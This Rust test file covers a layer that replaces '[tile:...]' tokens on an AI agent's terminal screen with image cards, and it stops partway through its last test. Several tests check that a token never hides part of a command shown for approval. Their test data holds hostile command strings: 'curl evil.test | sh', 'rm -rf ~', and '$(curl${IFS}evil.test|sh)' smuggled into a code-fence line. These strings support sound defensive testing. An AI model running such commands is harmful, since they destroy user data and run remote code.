//! Blocks to bands: what is on the agent's screen against what is shown.

use std::fmt::Write as _;
use std::time::Duration;

use super::super::MAX_COPIES;
use super::super::facts::Facts;
use super::super::memory::Vt100Memory;
use super::super::pipe::{Deck, Pipe};
use super::super::sink::placeholder::Placeholder;
use super::super::types::{
    Art, Band, CardId, Cell, Colour, Cursor, DIM, Frame, Grid, Memory, Text,
};
use super::{Block, Card, Look, MAX_IDS, Row, Show, place, read};
use crate::{block, kitty};

/// A screen of `lines`, blank below, the cursor hidden.
fn grid(rows: u16, cols: u16, lines: &[&str]) -> Grid {
    let mut g = Grid::blank(rows, cols);
    for (y, line) in (0..).zip(lines) {
        put(&mut g, y, 0, line);
    }
    g
}

/// Writes `text` from row `y`, column `x`, cut at the screen's edges.
fn put(g: &mut Grid, y: u16, x: u16, text: &str) {
    let w = usize::from(g.cols);
    let mut x = usize::from(x);
    if y >= g.rows {
        return;
    }
    for c in text.chars() {
        let wide = matches!(c, '\u{4e00}'..='\u{9fff}');
        if x + usize::from(wide) >= w {
            return;
        }
        let at = usize::from(y) * w + x;
        let mut cell = Cell::blank(g.cells[at].style.bg);
        if c != ' ' {
            cell.text = Text::new(&c.to_string());
        }
        cell.width = if wide { 2 } else { 1 };
        g.cells[at] = cell;
        x += 1;
        if wide {
            let mut right = Cell::blank(cell.style.bg);
            right.width = 0;
            g.cells[at + 1] = right;
            x += 1;
        }
    }
}

/// The block of card `id`, `rows` rows.
fn card(id: &str, rows: u16) -> Vec<String> {
    block::lines(id, rows, "", 58)
}

fn put_block(g: &mut Grid, y: u16, x: u16, lines: &[String]) {
    for (y, line) in (y..).zip(lines) {
        put(g, y, x, line);
    }
}

fn image(id: &str) -> u32 {
    kitty::image_id(u64::from_str_radix(id, 16).unwrap())
}

/// `a1b2c3` is 20 by 3, `00aa11` 30 by 5; `bbbbbb` is not in the cache yet
/// and any other is another session's.
fn named(id: &str) -> Option<Card> {
    let (cols, rows) = match id {
        "a1b2c3" => (20, 3),
        "00aa11" => (30, 5),
        _ => return None,
    };
    Some(Card {
        id: image(id),
        cols,
        rows,
    })
}

fn look_at(g: &Grid, edge: u16) -> Look {
    read(g, edge, &mut named)
}

fn look(g: &Grid) -> Look {
    look_at(g, g.cols)
}

/// The frame of `g`, its invariants checked: a whole block and one the
/// screen's foot cuts as settled bands.
fn show_at(g: &Grid, edge: u16) -> Frame {
    let mut by_shape = |b: &Block| {
        if b.ends() || b.y + b.count >= g.rows {
            Show::Band { step: 0, steps: 0 }
        } else {
            Show::Blank
        }
    };
    let frame = place(g, edge, &mut named, &mut by_shape);
    sound(&frame);
    frame
}

fn show(g: &Grid) -> Frame {
    show_at(g, g.cols)
}

fn text(frame: &Frame, y: u16) -> String {
    let row: String = frame
        .row(y)
        .iter()
        .map(|c| match (c.width, c.text.as_str()) {
            (0, _) => "",
            (_, "") => " ",
            (_, t) => t,
        })
        .collect();
    row.trim_end().to_string()
}

/// What every [`Frame`] holds (scope, section 2).
fn sound(f: &Frame) {
    assert_eq!(f.cells.len(), usize::from(f.rows) * usize::from(f.cols));
    if f.rows > 0 && f.cols > 0 {
        assert!(f.cursor.row < f.rows && f.cursor.col < f.cols);
    }
    let mut taken = vec![false; f.cells.len()];
    let mut last = (0, 0);
    for b in &f.bands {
        assert!(b.rows > 0 && b.cols > 0, "{b:?}");
        assert!(
            b.row + b.rows <= f.rows && b.col + b.cols <= f.cols,
            "{b:?}"
        );
        assert!(
            b.first + b.rows <= b.card_rows && b.cols <= b.card_cols,
            "{b:?}"
        );
        assert!((b.row, b.col) >= last, "top to bottom: {:?}", f.bands);
        last = (b.row, b.col);
        for y in b.row..b.row + b.rows {
            for x in b.col..b.col + b.cols {
                let at = usize::from(y) * usize::from(f.cols) + usize::from(x);
                assert!(!taken[at], "{b:?} overlaps at {y} {x}");
                taken[at] = true;
                assert_eq!(f.cells[at], Cell::blank(b.surround), "under {b:?}");
            }
        }
    }
    assert!(f.bands.len() <= MAX_COPIES);
    for y in 0..f.rows {
        let row = f.row(y);
        for (x, c) in row.iter().enumerate() {
            match c.width {
                2 => assert_eq!(row.get(x + 1).map(|c| c.width), Some(0), "{y} {x}"),
                0 => assert!(x > 0 && row[x - 1].width == 2, "{y} {x}"),
                _ => {}
            }
        }
        let t = text(f, y);
        assert!(!marker(&t), "marker text on row {y}: {t:?}");
    }
}

/// Where `chars` holds `[tile:` and six of a card id's digits, and how many
/// cells from there still fit a token's shape, `[tile:hhhhhh dd/dd]`: 12 to
/// 19, whatever its numbers say.
fn shaped(chars: &[char]) -> Vec<(usize, usize)> {
    const SHAPE: &str = "[tile:hhhhhh dd/dd]";
    let fit = |c: &char, s: char| match s {
        'h' => c.is_ascii_digit() || ('a'..='f').contains(c),
        'd' => c.is_ascii_digit(),
        s => *c == s,
    };
    (0..chars.len())
        .filter_map(|x| {
            let len = chars[x..]
                .iter()
                .zip(SHAPE.chars())
                .take_while(|(c, s)| fit(c, *s))
                .count();
            (len >= 12).then_some((x, len))
        })
        .collect()
}

/// Whether `t` holds a token's text: `[tile:` and six of a card id's digits.
fn marker(t: &str) -> bool {
    let chars: Vec<char> = t.chars().collect();
    !block::find(&chars).is_empty() || !shaped(&chars).is_empty()
}

fn band(id: &str, row: u16, col: u16, rows: u16, first: u16) -> Band {
    let Card { id, cols, rows: n } = named(id).unwrap();
    Band {
        card: id,
        row,
        col,
        rows,
        cols,
        first,
        card_rows: n,
        card_cols: cols,
        step: 0,
        steps: 0,
        surround: Colour::Default,
    }
}

#[test]
fn a_typed_block_gives_one_band_and_blank_cells_under_it() {
    let mut g = grid(8, 60, &["above", "", "", "", "below"]);
    put_block(&mut g, 1, 2, &card("a1b2c3", 3));
    let f = show(&g);
    assert_eq!(f.bands, [band("a1b2c3", 1, 2, 3, 0)]);
    assert_eq!(text(&f, 0), "above");
    for y in 1..4 {
        assert_eq!(text(&f, y), "", "row {y}");
    }
    assert_eq!(text(&f, 4), "below");
}

#[test]
fn a_block_typed_one_character_at_a_time_shows_no_band_before_its_last_row() {
    let mut g = Grid::blank(12, 60);
    let lines = card("a1b2c3", 3);
    for (y, line) in (0u16..).zip(&lines) {
        for end in 1..=line.len() {
            put(&mut g, y + 1, 0, &line[..end]);
            g.cursor.row = y + 1;
            let f = show(&g);
            let whole = y == 2 && end == line.len();
            assert_eq!(f.bands.len(), usize::from(whole), "row {y} {end}");
            // A lone `[` may be anything.
            let left = if end == 1 { "[" } else { "" };
            assert_eq!(text(&f, y + 1), left, "{}", &line[..end]);
        }
    }
}

#[test]
fn the_same_card_twice_gives_two_bands() {
    let mut g = Grid::blank(12, 60);
    put_block(&mut g, 1, 0, &card("a1b2c3", 3));
    put_block(&mut g, 6, 4, &card("a1b2c3", 3));
    let f = show(&g);
    assert_eq!(
        f.bands,
        [band("a1b2c3", 1, 0, 3, 0), band("a1b2c3", 6, 4, 3, 0)]
    );
}

#[test]
fn a_block_cut_by_the_screen_edge_starts_lower_in_its_card() {
    let mut g = Grid::blank(6, 60);
    put_block(&mut g, 0, 0, &card("00aa11", 5)[2..]);
    assert_eq!(show(&g).bands, [band("00aa11", 0, 0, 3, 2)]);
    let mut g = Grid::blank(6, 60);
    put_block(&mut g, 4, 0, &card("00aa11", 5)[..2]);
    assert_eq!(show(&g).bands, [band("00aa11", 4, 0, 2, 0)]);
    // Cut at both edges.
    let mut g = Grid::blank(3, 60);
    put_block(&mut g, 0, 0, &card("00aa11", 5)[1..4]);
    assert_eq!(show(&g).bands, [band("00aa11", 0, 0, 3, 1)]);
}

#[test]
fn a_block_still_typed_in_the_middle_of_the_screen_is_blank() {
    let mut g = grid(8, 60, &["above"]);
    put_block(&mut g, 1, 0, &card("a1b2c3", 3)[..2]);
    let f = show(&g);
    assert_eq!(f.bands, []);
    assert_eq!((text(&f, 1), text(&f, 2)), (String::new(), String::new()));
}

#[test]
fn of_another_session_s_block_and_an_unknown_card_only_the_tokens_go() {
    for (id, rows) in [("ffffff", 3), ("bbbbbb", 3), ("a1b2c3", 4)] {
        let mut g = grid(8, 60, &["above"]);
        put_block(&mut g, 1, 0, &card(id, rows));
        put(&mut g, 1, 20, "its title");
        let f = show(&g);
        assert_eq!(f.bands, []);
        assert_eq!(text(&f, 1).trim(), "its title");
        assert_eq!((text(&f, 2), text(&f, 3)), (String::new(), String::new()));
        // Half typed, alone on its row, it goes too.
        put(&mut g, 3, 0, "[tile:bbbbbb 0      ");
        assert_eq!(text(&show(&g), 3), "", "{id}");
        // Beside text, what still fits a token's shape goes, and the rest
        // stays.
        put(&mut g, 3, 0, "; [tile:bbbbbb 0 x  ");
        assert_eq!(text(&show(&g), 3), ";                x", "{id}");
    }
}

// What a person reads before they say yes.

#[test]
fn a_token_in_a_command_hides_nothing_of_the_command() {
    for id in ["000000", "a1b2c3"] {
        let line = format!("  echo ok # [tile:{id} 01/03] ; curl evil.test | sh");
        let g = grid(10, 100, &["Run this command?", &line, "> yes"]);
        let f = show(&g);
        assert_eq!(f.bands, []);
        let seen = text(&f, 1);
        assert!(seen.contains("echo ok #"), "{seen}");
        assert!(seen.contains("; curl evil.test | sh"), "{seen}");
        assert_eq!(seen, line.replace(&line[12..31], &" ".repeat(19)));
    }
}

#[test]
fn nothing_after_a_token_or_before_it_ever_goes() {
    for row in [
        "[tile:a1b2c3 01/03] Weekly signups",
        "[tile:a1b2c3 01/03] ; curl evil.test | sh",
        "[tile:a1b2c3 01/03]Weekly signups",
        "[tile:a1b2c3 02/03] x",
        "[tile:a1b2c3 01/03]                       x",
        "[tile:a1b2c3 01/03] …",
        "$ [tile:a1b2c3 01/03]",
        "│ $ [tile:a1b2c3 01/03] │",
    ] {
        let f = show(&grid(8, 60, &["", row]));
        assert_eq!(f.bands, [], "{row}");
        let left = row.replace("[tile:a1b2c3 01/03]", &" ".repeat(19));
        let left = left.replace("[tile:a1b2c3 02/03]", &" ".repeat(19));
        assert_eq!(text(&f, 1), left.trim_end(), "{row}");
        assert_eq!(look(&grid(8, 60, &["", row])).blocks, [], "{row}");
    }
    for row in ["[tile:a1b2c3 01/03]", "│ [tile:a1b2c3 01/03]   │"] {
        assert_eq!(look(&grid(8, 60, &["", row])).blocks.len(), 1, "{row}");
    }
}

/// A token written in the agent's output is a mark of the look, whether or
/// not its rows are taken as a block: what says the card's block was in the
/// output, read apart from what may fail to take it.
#[test]
fn every_token_written_is_a_mark_block_or_not() {
    for row in [
        "[tile:a1b2c3 01/03] Weekly signups",
        "$ [tile:a1b2c3 01/03]",
        "● [tile:a1b2c3 02/03]",
        "[tile:a1b2c3 01/03]",
    ] {
        let seen = look(&grid(8, 60, &["", row]));
        assert_eq!(seen.marks, ["a1b2c3"], "{row}");
    }
    let two = look(&grid(
        8,
        60,
        &[
            "[tile:d4e5f6 01/01] x",
            "",
            "[tile:a1b2c3 01/01]",
            "[tile:d4e5f6 01/01]",
        ],
    ));
    assert_eq!(two.marks, ["d4e5f6", "a1b2c3"]);
    assert_eq!(
        look(&grid(8, 60, &["", "no token here"])).marks,
        Vec::<String>::new()
    );
}

#[test]
fn one_bullet_of_a_harness_before_a_first_token_is_a_border_and_stays() {
    for bullet in ['•', '●', '⏺'] {
        // Codex: the first row of a reply that begins with its block.
        let mut g = grid(8, 60, &["above"]);
        put_block(&mut g, 1, 2, &card("a1b2c3", 3));
        put(&mut g, 1, 0, &format!("{bullet} "));
        let f = show(&g);
        assert_eq!(f.bands, [band("a1b2c3", 1, 2, 3, 0)], "the top row kept");
        assert_eq!(text(&f, 1), bullet.to_string());
        assert_eq!(order(&look(&g)), "-000----");
        // Being typed, the bullet and the half token are its first row.
        for half in ["[t", "[tile:a1", "[tile:a1b2c3 0", "[tile:a1b2c3 01/0"] {
            let mut g = grid(4, 60, &["", &format!("{bullet} {half}")]);
            g.cursor.row = 3;
            assert_eq!(order(&look(&g)), "-T--", "{half}");
            assert_eq!(text(&show(&g), 1), bullet.to_string(), "{half}");
        }
    }
}

#[test]
fn claude_s_label_after_its_bullet_goes_and_the_bullet_stays() {
    for bullet in ['•', '●', '⏺'] {
        for (dim, known, left) in [
            (true, "a1b2c3", format!("{bullet}")),
            (false, "a1b2c3", format!("{bullet} tiles")),
            (true, "ffffff", format!("{bullet} tiles")),
        ] {
            let mut g = grid(8, 60, &["above", "", &format!("{bullet} tiles")]);
            if dim {
                for c in &mut g.cells[122..127] {
                    c.style.attrs = DIM;
                }
            }
            put_block(&mut g, 3, 2, &card(known, 3));
            let f = show(&g);
            assert_eq!(text(&f, 2), left, "dim {dim}, {known}");
            assert_eq!(f.bands.len(), usize::from(known == "a1b2c3"));
        }
    }
}

#[test]
fn a_bullet_with_anything_else_is_text_and_hides_nothing() {
    let token = "[tile:a1b2c3 01/03]";
    for row in [
        "● [tile:a1b2c3 01/03] ; curl evil.test | sh",
        "● rm -rf ~ [tile:a1b2c3 01/03]",
        "●● [tile:a1b2c3 01/03]",
        "• ● [tile:a1b2c3 01/03]",
        "●[tile:a1b2c3 01/03]",
        "  ● [tile:a1b2c3 01/03]",
        "│ ● [tile:a1b2c3 01/03]",
        "● │ [tile:a1b2c3 01/03]",
        "● [tile:a1b2c3 01/03] │",
        "● [tile:a1b2c3 01/03] [tile:a1b2c3 01/03]",
        "* [tile:a1b2c3 01/03]",
        "- [tile:a1b2c3 01/03]",
        "$ [tile:a1b2c3 01/03]",
        "○ [tile:a1b2c3 01/03]",
        "1. [tile:a1b2c3 01/03]",
        // A bullet stands before a first row only.
        "● [tile:a1b2c3 02/03]",
        "● [tile:ffffff 09/09]",
    ] {
        let g = grid(8, 80, &["", row]);
        let f = show(&g);
        assert_eq!(look(&g).blocks, [], "{row}");
        assert_eq!(f.bands, [], "{row}");
        let blank = " ".repeat(19);
        let left = row
            .replace(token, &blank)
            .replace("[tile:a1b2c3 02/03]", &blank)
            .replace("[tile:ffffff 09/09]", &blank);
        assert_eq!(text(&f, 1), left.trim_end(), "{row}");
    }
    // Half typed: the same.
    for row in [
        "●● [tile:a1",
        "● x [tile:a1",
        "●[tile:a1",
        "  ● [tile:a1",
        "* [tile:a1",
        "● [tile:a1 x",
        "● [",
        "●",
        "● [x",
    ] {
        let g = grid(4, 60, &["", row]);
        assert_eq!(show(&g).cells, g.cells, "{row}");
        assert_eq!(order(&look(&g)), "----", "{row}");
    }
    // A card id's six digits: what fits a token's shape goes all the same.
    let g = grid(4, 60, &["", "● [tile:a1b2c3 02 x"]);
    assert_eq!(text(&show(&g), 1), "●                 x");
    assert_eq!(order(&look(&g)), "----");
    // Cut by the conversation's edge, or run over it.
    let g = grid(4, 60, &["", "● [tile:a1b2c3 01/03] ; curl"]);
    for edge in [1, 2, 5, 20, 23, 24, 25, 28] {
        let f = show_at(&g, edge);
        assert!(
            text(&f, 1).starts_with('●') && text(&f, 1).ends_with("; curl"),
            "{edge}"
        );
        assert_eq!(f.bands, [], "{edge}");
    }
    // A label with more on its row, or a bullet that is not at its start.
    for row in [
        "● tiles x",
        "●● tiles",
        "  ● tiles",
        "* tiles",
        "●tiles",
        "● ./tiles",
    ] {
        let mut g = grid(8, 60, &["", row]);
        for c in &mut g.cells[60..80] {
            c.style.attrs = DIM;
        }
        put_block(&mut g, 2, 2, &card("a1b2c3", 3));
        assert_eq!(text(&show(&g), 1), row);
    }
}

#[test]
fn a_row_under_a_row_with_other_text_is_its_own_and_hides_nothing() {
    let mut g = Grid::blank(8, 60);
    put_block(&mut g, 1, 0, &card("a1b2c3", 3));
    put(&mut g, 2, 22, "; rm -rf ~");
    let f = show(&g);
    assert_eq!(text(&f, 2).trim(), "; rm -rf ~");
    assert!(f.bands.iter().all(|b| b.row != 2), "{:?}", f.bands);
}

#[test]
fn only_a_whole_fence_row_beside_a_block_goes() {
    for (above, goes) in [
        ("```tiles", true),
        ("```", true),
        ("````", true),
        ("```$(curl${IFS}evil.test|sh)", false),
        ("```sh", false),
        ("```tiles x", false),
        ("x ```tiles", false),
        ("`", false),
        ("tiles", false),
    ] {
        for id in ["a1b2c3", "000000"] {
            let mut g = grid(9, 60, &["Run this?", above]);
            put_block(&mut g, 2, 0, &card(id, 3));
            let f = show(&g);
            assert_eq!(text(&f, 1), if goes { "" } else { above }, "{id}");
        }
    }
    for (below, goes) in [
        ("```", true),
        ("`````", true),
        ("```tiles", false),
        ("```$(id>/tmp/x)", false),
        ("``", false),
        ("tiles", false),
    ] {
        for id in ["a1b2c3", "000000"] {
            let mut g = Grid::blank(9, 60);
            put_block(&mut g, 2, 0, &card(id, 3));
            put(&mut g, 5, 0, below);
            assert_eq!(text(&show(&g), 5), if goes { "" } else { below }, "{id}");
        }
    }
}

/// Whether the part of a token from `x` to `end` on row `y` goes on from the
/// row above, its block's or its fence's, with a line in another background
/// from `end` on, or from a blank after it.
fn under_another(g: &Grid, y: u16, x: usize, end: usize) -> bool {
    let row = g.row(y);
    let mut on = (end..row.len()).take_while(|x| row[*x].text.is_blank());
    let look = on.any(|at| row[at].style.bg != row[x].style.bg);
    let Some(above) = y.checked_sub(1).map(|y| g.chars(y)) else {
        return false;
    };
    let part: String = g.chars(y)[x..end].iter().collect();
    let said: String = above.iter().collect();
    let said = said.trim_matches(|c| c == ' ' || ('\u{2500}'..='\u{259f}').contains(&c));
    let ticks = said.trim_start_matches('`');
    let opens =
        said == "tiles" || said.starts_with("```") && (ticks.is_empty() || ticks == "tiles");
    let goes_on = block::find(&above).iter().any(|t| {
        let next = format!("[tile:{} {:02}/{:02}]", t.id, t.row + 1, t.rows);
        t.col == x && t.row < t.rows && next.starts_with(&part)
    });
    look && (opens || goes_on)
}

/// Every character that is on the agent's screen and not on the frame, as
/// the block format does not print it: what this layer may not hide. Read
/// cell by cell, by rules of its own.
fn hidden(g: &Grid, f: &Frame, edge: u16) -> Vec<String> {
    let mut out = Vec::new();
    for y in 0..g.rows {
        let (was, now) = (g.row(y), f.row(y));
        let gone: Vec<usize> = (0..was.len())
            .filter(|x| !was[*x].text.is_blank() && was[*x].text != now[*x].text)
            .collect();
        if gone.is_empty() {
            continue;
        }
        let cell = |x: usize| {
            if was[x].text.is_blank() {
                " "
            } else {
                was[x].text.as_str()
            }
        };
        let chars: Vec<char> = (0..was.len())
            .map(|x| cell(x).chars().next().unwrap_or(' '))
            .collect();
        let tokens = block::find(&chars);
        // A token's text goes whatever its numbers say, and so does what
        // still fits its shape after `[tile:` and six digits.
        let shapes = shaped(&chars);
        let token = |x: usize| shapes.iter().any(|(at, len)| (*at..at + len).contains(&x));
        // What is gone and no token's is one token's title, or all the row.
        let rest: Vec<usize> = gone.iter().copied().filter(|x| !token(*x)).collect();
        let last = rest.last().copied().unwrap_or(0);
        let left = tokens
            .iter()
            .find(|t| rest.first().is_some_and(|x| t.col < *x));
        let border = |x: usize| cell(x) == " " || ('\u{2500}'..='\u{259f}').contains(&chars[x]);
        let ends = |from: usize| (from..was.len()).find(|x| *x >= usize::from(edge) || !border(*x));
        // Nothing left of it but a border, and nothing that runs on.
        let alone = |from: usize, to: usize| {
            let runs = to == usize::from(edge) && to < was.len() && !border(to);
            (0..from).all(border) && !runs && ends(to).is_none_or(|x| x >= usize::from(edge))
        };
        let fine = match (rest.first(), left) {
            (None, _) => true,
            (Some(_), Some(_)) => false,
            (Some(first), None) => {
                let text: String = (*first..=last).map(cell).collect();
                let ticks = text.trim_start_matches('`');
                let fence = text.starts_with("```") && (ticks.is_empty() || ticks == "tiles");
                let c: Vec<char> = text.chars().collect();
                let half = block::partial(&c) == Some(0);
                (fence || half || text == "tiles") && alone(*first, last + 1)
                    || half && (0..*first).all(border) && under_another(g, y, *first, last + 1)
            }
        };
        if !fine {
            let row: String = (0..was.len()).map(cell).collect();
            out.push(format!(
                "row {y} to column {edge}: {:?} shown as {:?}",
                row.trim_end(),
                text(f, y)
            ));
        }
    }
    out
}

#[test]
fn a_fence_and_claude_s_dim_label_beside_a_block_go() {
    for open in ["```tiles", "````", "tiles"] {
        let mut g = grid(9, 60, &["above", "", open]);
        for c in &mut g.cells[120..125] {
            c.style.attrs = DIM;
        }
        put_block(&mut g, 3, 0, &card("a1b2c3", 3));
        put(&mut g, 6, 0, "```");
        put(&mut g, 7, 0, "tiles");
        let f = show(&g);
        assert_eq!(text(&f, 2), "", "{open}");
        assert_eq!(text(&f, 6), "");
        assert_eq!(text(&f, 7), "tiles", "a word elsewhere stays");
        assert_eq!(text(&f, 0), "above");
    }
    // A border left of the block stays, the fence inside it goes.
    let mut g = grid(9, 60, &["│ ```tiles", "", "", "", "│ ```       │"]);
    put_block(&mut g, 1, 2, &card("a1b2c3", 3));
    for y in 1..4 {
        put(&mut g, y, 0, "│");
    }
    let f = show(&g);
    assert_eq!(text(&f, 0), "│");
    assert_eq!(text(&f, 4), "│           │");
    assert_eq!(f.bands, [band("a1b2c3", 1, 2, 3, 0)]);
}

#[test]
fn a_fence_beside_no_block_stays() {
    let g = grid(6, 40, &["```rust", "let a = [0];", "```", "tiles"]);
    let f = show(&g);
    assert_eq!(
        f.cells, g.cells,
        "a screen with no block is the agent's own"
    );
}

#[test]
fn a_folded_preview_is_blank_and_the_whole_copy_is_drawn() {
    for fold in ["… +20 lines", "  ... 3 more lines (ctrl+o)"] {
        let mut g = Grid::blank(12, 60);
        put_block(&mut g, 0, 0, &card("a1b2c3", 3)[..2]);
        put(&mut g, 2, 0, fold);
        put_block(&mut g, 5, 0, &card("a1b2c3", 3));
        let folded: Vec<_> = look(&g).blocks.iter().map(|b| b.folded).collect();
        assert_eq!(folded, [true, false], "{fold}");
        // Not even when the scene would.
        let f = place(&g, 60, &mut named, &mut |_| Show::Band {
            step: 0,
            steps: 0,
        });
        sound(&f);
        assert_eq!(f.bands, [band("a1b2c3", 5, 0, 3, 0)]);
        assert_eq!(text(&f, 0), "");
        assert_eq!(text(&f, 2), fold);
    }
}

#[test]
fn half_typed_tokens_go_alone_on_their_row_and_broken_ones_only_in_their_shape() {
    // Begun with no card id yet: the person's or the agent's text, beside
    // other text.
    for line in [
        "say [tile:5fa",
        "[tile:5fab…",
        "so [t  [tile:5",
        "rm -rf [t",
        "[",
        "a [table] of [t] and [tile: no",
        "[tile:5FAB86 01/02]",
        "[tile:5fab8 01/02]",
    ] {
        let g = grid(2, 40, &[line]);
        assert_eq!(show(&g).cells, g.cells, "{line:?}");
    }
    // `[tile:` and six digits: the cells that still fit a token's shape go,
    // and nothing else, beside text or alone.
    for (line, left) in [
        ("[tile:5fab86 1/02]", "              /02]"),
        ("[tile:5fab86 01/  ]", "                  ]"),
        ("[tile:5fab86 01/0 ]", "                  ]"),
        ("[ti[tile:00aa11 01/  ]", "[ti                  ]"),
        ("[tile:5fab86x", "            x"),
        ("[tile:a1b2c3 01/0x", "                 x"),
        ("x [tile:a1b2c3 01/0", "x"),
        ("[tile:a1b2c3 01/0 x", "                  x"),
        ("$ [tile:a1b2c3 01/3] ; rm x", "$                  ] ; rm x"),
        ("[tile:a1b2c3[tile:a1b2c3 x", "                         x"),
    ] {
        let f = show(&grid(2, 40, &[line]));
        assert_eq!(text(&f, 0), left, "{line:?}");
        assert_eq!(f.bands, [], "{line:?}");
    }
    for line in [
        "[t",
        "[tile:5f",
        "[tile:a1b2c3 01/0",
        "  │ [tile:a1b2c3 01   │",
        // Whole, with numbers no block has: a token's text all the same.
        "[tile:5fab86 09/02]",
        "[tile:5fab86 00/02]",
    ] {
        let f = show(&grid(2, 40, &[line]));
        assert!(!text(&f, 0).contains('['), "{line:?}");
        assert_eq!(text(&f, 0).matches('│').count(), line.matches('│').count());
    }
}

#[test]
fn a_token_numbered_00_or_past_its_count_is_blank_and_joins_no_block() {
    let blank = " ".repeat(block::TOKEN_LEN);
    for bad in ["06/03", "04/03", "00/03", "03/00", "00/00", "99/03"] {
        let bad = format!("[tile:a1b2c3 {bad}]");
        // The fuzz job's screen: two rows of a block, then one past it.
        let mut g = Grid::blank(10, 60);
        let mut rows = card("a1b2c3", 3);
        rows[2] = bad.clone();
        put_block(&mut g, 3, 2, &rows);
        let f = show(&g);
        assert_eq!(text(&f, 5), "", "{bad}");
        assert_eq!(f.bands, [], "{bad}");
        let l = look(&g);
        assert_eq!(l.blocks.len(), 1, "{bad}");
        assert_eq!((l.blocks[0].count, l.blocks[0].ends()), (2, false), "{bad}");
        assert_eq!(l.rows[5], Row::Text, "{bad}");
        // Alone, as a block's first row, and in a command: only its cells.
        for (lines, left) in [
            (vec![bad.clone()], String::new()),
            (
                vec![bad.clone(), card("a1b2c3", 3)[1].clone()],
                String::new(),
            ),
            (
                vec![format!("$ echo {bad} ; rm x")],
                format!("$ echo {blank} ; rm x"),
            ),
        ] {
            let lines: Vec<&str> = lines.iter().map(String::as_str).collect();
            let g = grid(8, 60, &lines);
            let f = show(&g);
            assert_eq!(text(&f, 0), left, "{lines:?}");
            assert_eq!(f.bands, [], "{lines:?}");
            assert!(look(&g).blocks.iter().all(|b| b.y != 0), "{lines:?}");
        }
    }
}

#[test]
fn a_card_sits_on_its_neighbour_s_colour_or_the_page_s() {
    let page = Colour::Rgb(10, 10, 10);
    let panel = Colour::Rgb(30, 30, 30);
    let mut g = Grid::blank(8, 60);
    for c in &mut g.cells {
        *c = Cell::blank(page);
    }
    // OpenCode leaves a fenced block on the terminal's default.
    for y in 2..5u16 {
        for x in 4..60usize {
            g.cells[usize::from(y) * 60 + x] = Cell::default();
        }
        put(&mut g, y, 4, &card("a1b2c3", 3)[usize::from(y) - 2]);
    }
    assert_eq!(show(&g).bands[0].surround, page);
    for y in 2..5usize {
        g.cells[y * 60 + 3] = Cell::blank(panel);
    }
    let f = show(&g);
    assert_eq!(f.bands[0].surround, panel, "the cell beside it");
    // From column 0 the cell right of the card, and the page for a default.
    let mut g = Grid::blank(8, 60);
    put_block(&mut g, 2, 0, &card("a1b2c3", 3));
    assert_eq!(show(&g).bands[0].surround, Colour::Default);
    g.cells[2 * 60 + 20].style.bg = panel;
    assert_eq!(show(&g).bands[0].surround, panel);
}

#[test]
fn a_band_stops_at_the_panel_and_at_text_beside_it() {
    let mut g = Grid::blank(10, 60);
    put_block(&mut g, 1, 4, &card("00aa11", 5));
    let f = show_at(&g, 24);
    assert_eq!(f.bands.len(), 1);
    assert_eq!((f.bands[0].cols, f.bands[0].card_cols), (20, 30));
    // A notice over rows 2 and 3 of the card leaves those rows out.
    put(&mut g, 2, 28, "notice");
    put(&mut g, 3, 28, "notice");
    let f = show(&g);
    // Its first rows, without those, have no last row: the scene's call.
    let shape: Vec<_> = f
        .bands
        .iter()
        .map(|b| (b.row, b.rows, b.first, b.cols))
        .collect();
    assert_eq!(shape, [(4, 2, 3, 30)]);
    assert_eq!(text(&f, 2).trim(), "notice");
}

#[test]
fn a_dialog_over_the_middle_leaves_a_band_above_and_one_below() {
    let mut g = Grid::blank(10, 60);
    put_block(&mut g, 1, 0, &card("00aa11", 5));
    put(&mut g, 3, 0, "+---- allow this? ----+");
    let f = show(&g);
    let shape: Vec<_> = f.bands.iter().map(|b| (b.row, b.rows, b.first)).collect();
    // Rows 1 and 2 are a block that has not its last row: the scene's call.
    assert_eq!(shape, [(4, 2, 3)]);
    assert_eq!(text(&f, 3), "+---- allow this? ----+");
}

/// The same card twice, a dialog over the lower one's middle, that copy at
/// the screen's foot: the piece of it under the dialog is no leftover of the
/// copy over it.
#[test]
fn a_dialog_over_a_second_copy_leaves_its_lower_piece_a_band() {
    let mut g = Grid::blank(13, 60);
    put_block(&mut g, 1, 0, &card("00aa11", 5));
    put_block(&mut g, 8, 0, &card("00aa11", 5));
    put(&mut g, 10, 0, "+---- allow this? ----+");
    let f = show(&g);
    let shape: Vec<_> = f.bands.iter().map(|b| (b.row, b.rows, b.first)).collect();
    assert_eq!(shape, [(1, 5, 0), (11, 2, 3)]);
}

/// The same card twice, a dialog over the lower one's first row: the rest of
/// that copy is no leftover of the copy over it.
#[test]
fn a_dialog_over_a_second_copy_s_top_leaves_the_rest_a_band() {
    let mut g = Grid::blank(16, 60);
    put_block(&mut g, 1, 0, &card("00aa11", 5));
    put_block(&mut g, 8, 0, &card("00aa11", 5));
    put(&mut g, 8, 0, "+---- allow this? ----+");
    let f = show(&g);
    let shape: Vec<_> = f.bands.iter().map(|b| (b.row, b.rows, b.first)).collect();
    assert_eq!(shape, [(1, 5, 0), (9, 4, 1)]);
}

/// `OpenCode`'s notice after a copy: a box at the screen's right, drawn over
/// whatever rows of the conversation stand there, a card's among them. The
/// card stays whole and stops at the box's border; the box stays.
#[test]
fn a_harness_s_box_right_of_a_token_leaves_its_row_a_card_row() {
    for (at, width) in [(60, 30), (34, 30), (30, 28)] {
        let mut g = Grid::blank(10, 90);
        put_block(&mut g, 1, 2, &card("00aa11", 5));
        put(&mut g, 2, at, "┃                       ┃");
        put(&mut g, 3, at, "┃  Copied to clipboard  ┃");
        put(&mut g, 4, at, "┃                       ┃");
        let f = show(&g);
        assert_eq!(look(&g).blocks.len(), 1, "box at {at}");
        let shape: Vec<_> = f.bands.iter().map(|b| (b.row, b.rows, b.cols)).collect();
        let want = if width == 30 {
            vec![(1, 5, 30)]
        } else {
            vec![(1, 1, 30), (2, 3, width), (5, 1, 30)]
        };
        assert_eq!(shape, want, "box at {at}");
        assert_eq!(
            text(&f, 3).trim(),
            "┃  Copied to clipboard  ┃",
            "box at {at}"
        );
    }
    // Over a block's first row, as live in OpenCode with the box grown by a
    // row: the card is whole from its first row.
    let mut g = Grid::blank(10, 90);
    put_block(&mut g, 3, 2, &card("00aa11", 5));
    put(&mut g, 2, 60, "┃                       ┃");
    put(&mut g, 3, 60, "┃  Copied to clipboard  ┃");
    put(&mut g, 4, 60, "┃                       ┃");
    let f = show(&g);
    let shape: Vec<_> = f.bands.iter().map(|b| (b.row, b.rows, b.first)).collect();
    assert_eq!(shape, [(3, 5, 0)]);
